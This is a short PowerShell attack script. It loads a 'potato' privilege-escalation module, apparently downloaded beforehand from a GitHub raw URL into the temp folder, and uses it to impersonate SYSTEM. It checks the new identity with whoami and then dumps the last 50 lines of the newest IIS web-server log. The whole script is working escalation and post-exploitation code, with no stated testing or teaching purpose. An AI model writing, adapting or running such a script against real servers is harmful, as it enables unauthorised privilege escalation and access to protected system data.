
$ErrorActionPreference = 'Stop'
$base = 'https://raw.githubusercontent.com/rave76/nemesiis-sigpotato-tmp/master'
$sp = "$env:TEMP\invoke-potato.ps1"
# Step: download (caller does this via curl.exe first)
. $sp
# Impersonate SYSTEM in current thread (no shellcode needed)
Invoke-Potato
Write-Output ('TOKEN:' + (whoami))
# Now running as SYSTEM - read IIS logs
$logdir = 'C:\inetpub\logs\LogFiles\W3SVC1'
$files = Get-ChildItem $logdir -Filter 'u_ex*.log' -ErrorAction Stop
Write-Output ('LOGCOUNT:' + $files.Count)
foreach ($f in $files | Select-Object -Last 1) {
    Write-Output ('=== ' + $f.Name + ' ===')
    Get-Content $f.FullName | Select-Object -Last 50
}
